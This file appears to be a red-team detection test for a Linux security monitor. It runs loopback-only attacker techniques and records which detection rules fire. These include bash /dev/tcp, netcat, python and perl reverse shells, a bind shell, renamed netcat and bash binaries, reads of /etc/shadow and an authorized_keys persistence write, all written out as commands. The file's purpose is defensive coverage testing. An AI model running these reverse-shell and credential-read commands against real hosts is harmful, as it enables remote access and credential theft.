"""Red-team detection run: common attacker techniques against the real monitor.

Run on the prepared target as the ORDINARY owner while the root sensor and the
monitor are running (incidents in ~/.linxai/security.sqlite):

    LINXAI_TEST_REDTEAM=1 python3 -B scripts/redteam_detect.py --out redteam-detect.json

Every technique is harmless and stays on loopback: "reverse shells" only connect to
a local listener and send one line; tools are do-nothing copies; credential reads are
refused by the kernel (the attempt is what is observed). Each case states what the
current rules are EXPECTED to do. A miss that the rules cannot see is reported as a
known gap, never as a pass, so the run measures coverage instead of confirming it.
"""
import argparse
import json
import os
from pathlib import Path
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import time

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
from scripts.accept_detection import incidents_since   # noqa: E402  (same store reader)


class _Existing:
    """A service already listens on the fixed port (e.g. a lab web server on 4444): any
    listener is a valid connect target for these fixtures, so reuse it."""
    def close(self): pass


def listen(family=socket.AF_INET, host="127.0.0.1", port=0):
    server = socket.socket(family, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        server.bind((host, port))
    except OSError as exc:
        server.close()
        if port and exc.errno == 98:          # EADDRINUSE
            return _Existing(), port
        raise
    server.listen(16)

    def serve():
        while True:
            try:
                conn, _ = server.accept()
            except OSError:
                return
            with conn:
                conn.settimeout(2)
                try: conn.recv(64)
                except OSError: pass
    threading.Thread(target=serve, daemon=True).start()
    return server, server.getsockname()[1]


def run(argv, timeout=8, **kw):
    child = subprocess.Popen(argv, stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, **kw)
    try:
        child.wait(timeout)
    except subprocess.TimeoutExpired:
        child.kill(); child.wait()
    return child.pid


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--state", default=str(Path.home() / ".linxai"))
    parser.add_argument("--out", default="redteam-detect.json")
    parser.add_argument("--wait", type=float, default=12.0, help="seconds to wait for an incident per case")
    args = parser.parse_args(argv)
    if os.environ.get("LINXAI_TEST_REDTEAM") != "1":
        print("PENDING: opt in with LINXAI_TEST_REDTEAM=1 on the prepared isolated target"); return 3
    if os.getuid() == 0:
        raise PermissionError("Run as the ordinary owner, like an attacker who gained a user shell")
    store = Path(args.state) / "security.sqlite"
    if not store.exists():
        print("FAIL: no monitor store; start the sensor and the monitor first"); return 2
    normal, port = listen()                              # an ordinary high port
    c2, c2_port = listen(port=4444)                      # a classic C2 / backdoor port
    v6, v6_port = listen(socket.AF_INET6, "::1")
    nc = os.path.realpath(shutil.which("nc") or "/usr/bin/nc")
    py = sys.executable
    connect = f"import socket;s=socket.create_connection(('127.0.0.1',{{}}),3);s.sendall(b'redteam\\n');s.close()"
    results = []
    with tempfile.TemporaryDirectory(prefix="redteam-", dir=Path.home()) as temp:
        home = Path(temp)
        for name in ("nmap", "scan-helper"):
            (home / name).write_text("#!/bin/sh\nexit 0\n"); (home / name).chmod(0o700)
        shutil.copy(nc, home / "kworker"); (home / "kworker").chmod(0o700)          # renamed netcat
        tmp_tool = Path(tempfile.mkdtemp(prefix="rt-", dir="/tmp")) / "updater"
        shutil.copy("/usr/bin/true", tmp_tool); tmp_tool.chmod(0o700)
        tmp_dir = str(tmp_tool.parent)
        (tmp_tool.parent / "linger").write_text("#!/bin/sh\nsleep 3\n"); (tmp_tool.parent / "linger").chmod(0o700)
        shutil.copy(os.path.realpath("/bin/bash"), home / "kw"); (home / "kw").chmod(0o700)         # renamed shell
        (home / "sync.sh").write_text(f"#!/bin/bash\nexec 3<>/dev/tcp/127.0.0.1/{port}; echo redteam >&3; sleep 3; exec 3>&-\n")
        (home / "sync.sh").chmod(0o700)
        cases = [
            # (id, technique, expected rule or None for a known gap, argv)
            ("bash_dev_tcp_reverse_shell", "T1059.004 reverse shell via bash /dev/tcp", "shell_network_connection",
             ["/bin/bash", "-c", f"exec 3<>/dev/tcp/127.0.0.1/{port}; echo redteam >&3; exec 3>&-"]),
            ("netcat_reverse_shell", "T1059 netcat call-back", "shell_network_connection",
             [nc, "-w", "2", "127.0.0.1", str(port)]),
            # Real reverse/bind shells attach a shell to the socket; the "shell" here only runs `sleep 3`.
            ("python_reverse_shell", "T1059.006 python reverse shell (socket dup2'd to a shell)", "remote_shell_socket_stdio",
             [py, "-c", f"import socket,os;s=socket.create_connection(('127.0.0.1',{port}),3);"
                        "[os.dup2(s.fileno(),f) for f in (0,1,2)];os.execv('/bin/sh',['sh','-c','sleep 3'])"]),
            ("python_pty_reverse_shell", "T1059.006 python pty.spawn reverse shell", "remote_shell_socket_stdio",
             [py, "-c", f"import socket,os,pty;s=socket.create_connection(('127.0.0.1',{port}),3);"
                        "[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn(['/bin/sh','-c','sleep 3'])"]),
            ("perl_reverse_shell", "T1059 perl reverse shell", "remote_shell_socket_stdio",
             ["/usr/bin/perl", "-e", f"use Socket;socket(S,PF_INET,SOCK_STREAM,getprotobyname('tcp'));"
                                     f"connect(S,sockaddr_in({port},inet_aton('127.0.0.1'))) or exit 1;"
                                     "open(STDIN,'>&S');open(STDOUT,'>&S');open(STDERR,'>&S');exec('/bin/sh','-c','sleep 3');"]),
            ("inbound_bind_shell", "T1059 bind shell on 4446 (inbound connection drives a shell)", "remote_shell_socket_stdio",
             ["/bin/bash", "-c", f"{py} -c \"import socket,os;l=socket.socket();l.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);"
                                 "l.bind(('127.0.0.1',4446));l.listen(1);c,_=l.accept();[os.dup2(c.fileno(),f) for f in (0,1,2)];"
                                 f"os.execv('/bin/sh',['sh','-c','sleep 3'])\" & sleep 1; {py} -c \"{connect.format(4446)}\"; wait"]),
            ("renamed_netcat", "T1036.003 masquerading: netcat copied as 'kworker'", "masqueraded_tool_execution",
             [str(home / "kworker"), "-w", "2", "127.0.0.1", str(port)]),
            ("c2_backdoor_port", "T1571 connection to a classic backdoor port (4444)", "unusual_connection_attempt",
             [py, "-c", connect.format(c2_port)]),
            ("ipv6_reverse_shell", "reverse shell over IPv6 loopback", "shell_network_connection",
             ["/bin/bash", "-c", f"exec 3<>/dev/tcp/::1/{v6_port}; echo redteam >&3; exec 3>&-"]),
            ("attack_tool_by_name", "T1046 scanner executed as 'nmap'", "attack_tool_execution", [str(home / "nmap")]),
            ("exec_from_tmp", "T1204 payload executed from /tmp", "temporary_executable_attempt", [str(tmp_tool)]),
            ("read_etc_shadow", "T1003.008 credential dump attempt on /etc/shadow", "sensitive_file_attempt",
             ["/usr/bin/cat", "/etc/shadow"]),
            ("read_etc_gshadow", "T1003.008 credential dump attempt on /etc/gshadow", "sensitive_file_attempt",
             ["/usr/bin/cat", "/etc/gshadow"]),
            ("persistence_authorized_keys", "T1098.004 open ~/.ssh/authorized_keys for writing (no bytes written)",
             "persistence_write_attempt",
             [py, "-c", "import os,pathlib;p=pathlib.Path.home()/'.ssh';p.mkdir(mode=0o700,exist_ok=True);open(p/'authorized_keys','a').close()"]),
            # Audit 11 Dec 2026 (CS-01, CS-04): the same techniques with a relative name, through
            # /proc/<pid>/root, or with a renamed shell. A fifth item is Popen keyword arguments.
            ("exec_relative_from_tmp", "T1204 payload run as ./linger from its /tmp directory (lives 3 s)",
             "temporary_executable_attempt", ["./linger"], {"cwd": tmp_dir}),
            ("read_shadow_relative", "T1003.008 cat shadow with /etc as the working directory", "sensitive_file_attempt",
             ["/usr/bin/cat", "shadow"], {"cwd": "/etc"}),
            ("read_shadow_dotdot", "T1003.008 cat ../etc/shadow from /tmp", "sensitive_file_attempt",
             ["/usr/bin/cat", "../etc/shadow"], {"cwd": "/tmp"}),
            ("read_shadow_proc_root", "T1003.008 cat /proc/self/root/etc/shadow (needs the 11 Dec probes)",
             "sensitive_file_attempt", ["/usr/bin/cat", "/proc/self/root/etc/shadow"]),
            ("renamed_shell_reverse_shell", "T1036.003 bash copied as 'kw' opens /dev/tcp", "masqueraded_tool_execution",
             [str(home / "kw"), "-c", f"exec 3<>/dev/tcp/127.0.0.1/{port}; echo redteam >&3; sleep 3; exec 3>&-"]),
            ("script_reverse_shell", "T1059.004 a bash script (task name sync.sh) opens /dev/tcp", "shell_network_connection",
             [str(home / "sync.sh")]),
            # Expected gaps: an instant payload under a wrapper that changed directory leaves no
            # live process to ask for the directory / no shell attached / an unknown script under a new name / a bare listener.
            ("exec_relative_instant_under_wrapper", "sh -c 'cd /tmp/..; ./updater' where both exit at once", None,
             ["/bin/sh", "-c", f"cd {tmp_dir} && ./updater"]),
            ("python_socket_client_only", "python opens a socket on an ordinary port, no shell attached", None,
             [py, "-c", connect.format(port)]),
            ("perl_socket_client_only", "perl opens a socket on an ordinary port, no shell attached", None,
             ["/usr/bin/perl", "-MIO::Socket::INET", "-e", f"IO::Socket::INET->new('127.0.0.1:{port}') or exit 1"]),
            ("attack_tool_renamed", "T1036 an unknown scanner script under a new name", None, [str(home / "scan-helper")]),
            ("inbound_listener_only", "netcat listening on 4445, no shell attached", None,
             ["/bin/bash", "-c", f"timeout 5 {nc} -l 127.0.0.1 4445 & sleep 1; {py} -c \"{connect.format(4445)}\"; wait"]),
        ]
        controls = [("benign_curl", ["/usr/bin/curl", "-s", "-m", "2", f"http://127.0.0.1:{port}/"]),
                    ("benign_python_connect", [py, "-c", connect.format(port)]),
                    ("benign_ls", ["/usr/bin/ls", "/etc"]),
                    # RB-03: a UDP "connect" by a shell is not a shell connection.
                    ("benign_shell_udp", ["/bin/bash", "-c", f"echo x > /dev/udp/127.0.0.1/{port}"]),
                    ("benign_relative_read", ["/usr/bin/cat", "hostname"], {"cwd": "/etc"})]
        for case_id, technique, expected, command, *extra in cases:
            started = time.time()
            pid = run(command, **(extra[0] if extra else {}))
            deadline, found = time.monotonic() + args.wait, []
            while time.monotonic() < deadline:
                found = [r for r in incidents_since(store, started) if r["evidence"].get("pid") == pid
                         or any(hop.get("pid") == pid for hop in (r.get("lineage") or {}).get("chain", []))   # forked shells
                         or r["evidence"]["target"].get("port") in (port, c2_port, v6_port, 4445, 4446) and r["created"] >= started]
                if found and (expected is None or any(r["rule"] == expected for r in found)):
                    break
                time.sleep(0.5)
            rules = sorted({r["rule"] for r in found})
            if expected:
                verdict = "DETECTED" if expected in rules else "MISSED"
            else:
                verdict = "DETECTED (better than expected)" if rules else "GAP (not detected, as the rules predict)"
            latency = round(min((r["created"] for r in found), default=started) - started, 2) if found else None
            # RB-03: one connection must be one incident (it was two: system call and TCP hook).
            seen = [(r["rule"], r["evidence"].get("pid"), r["evidence"]["target"].get("address"), r["evidence"]["target"].get("port"))
                    for r in found if r["evidence"].get("kind") == "network_connect"]
            repeated = sorted({key[0] for key in seen if seen.count(key) > 1})
            results.append({"id": case_id, "technique": technique, "expected_rule": expected, "rules": rules,
                            "verdict": verdict, "latency_s": latency, "incidents": len(found), "repeated_rules": repeated,
                            "resolutions": sorted({r["evidence"]["target"].get("resolution") for r in found
                                                   if r["evidence"]["target"].get("resolution")})})
            print(f"{verdict:42} {case_id:30} {rules}", flush=True)
            time.sleep(1.5)                                  # keep cases apart in time
        false_alarms = []
        for control_id, command, *extra in controls:
            started = time.time()
            pid = run(command, **(extra[0] if extra else {}))
            time.sleep(4)
            hits = [r["rule"] for r in incidents_since(store, started, slack=0) if r["evidence"].get("pid") == pid]
            false_alarms += [{"control": control_id, "rules": hits}] if hits else []
            print(("FALSE ALARM " if hits else "clean       ") + control_id, hits, flush=True)
        shutil.rmtree(tmp_tool.parent, ignore_errors=True)
    for server in (normal, c2, v6):
        server.close()
    summary = {"detected_expected": sum(r["verdict"] == "DETECTED" for r in results),
               "expected_detections": sum(bool(r["expected_rule"]) for r in results),
               "missed_expected": [r["id"] for r in results if r["verdict"] == "MISSED"],
               "known_gaps_confirmed": [r["id"] for r in results if r["verdict"].startswith("GAP")],
               "repeated_incidents": [r["id"] for r in results if r["repeated_rules"]],
               "false_alarms": false_alarms}
    Path(args.out).write_text(json.dumps({"summary": summary, "cases": results}, indent=2) + "\n")
    print(json.dumps(summary, indent=1))
    return 0 if not summary["missed_expected"] and not false_alarms and not summary["repeated_incidents"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
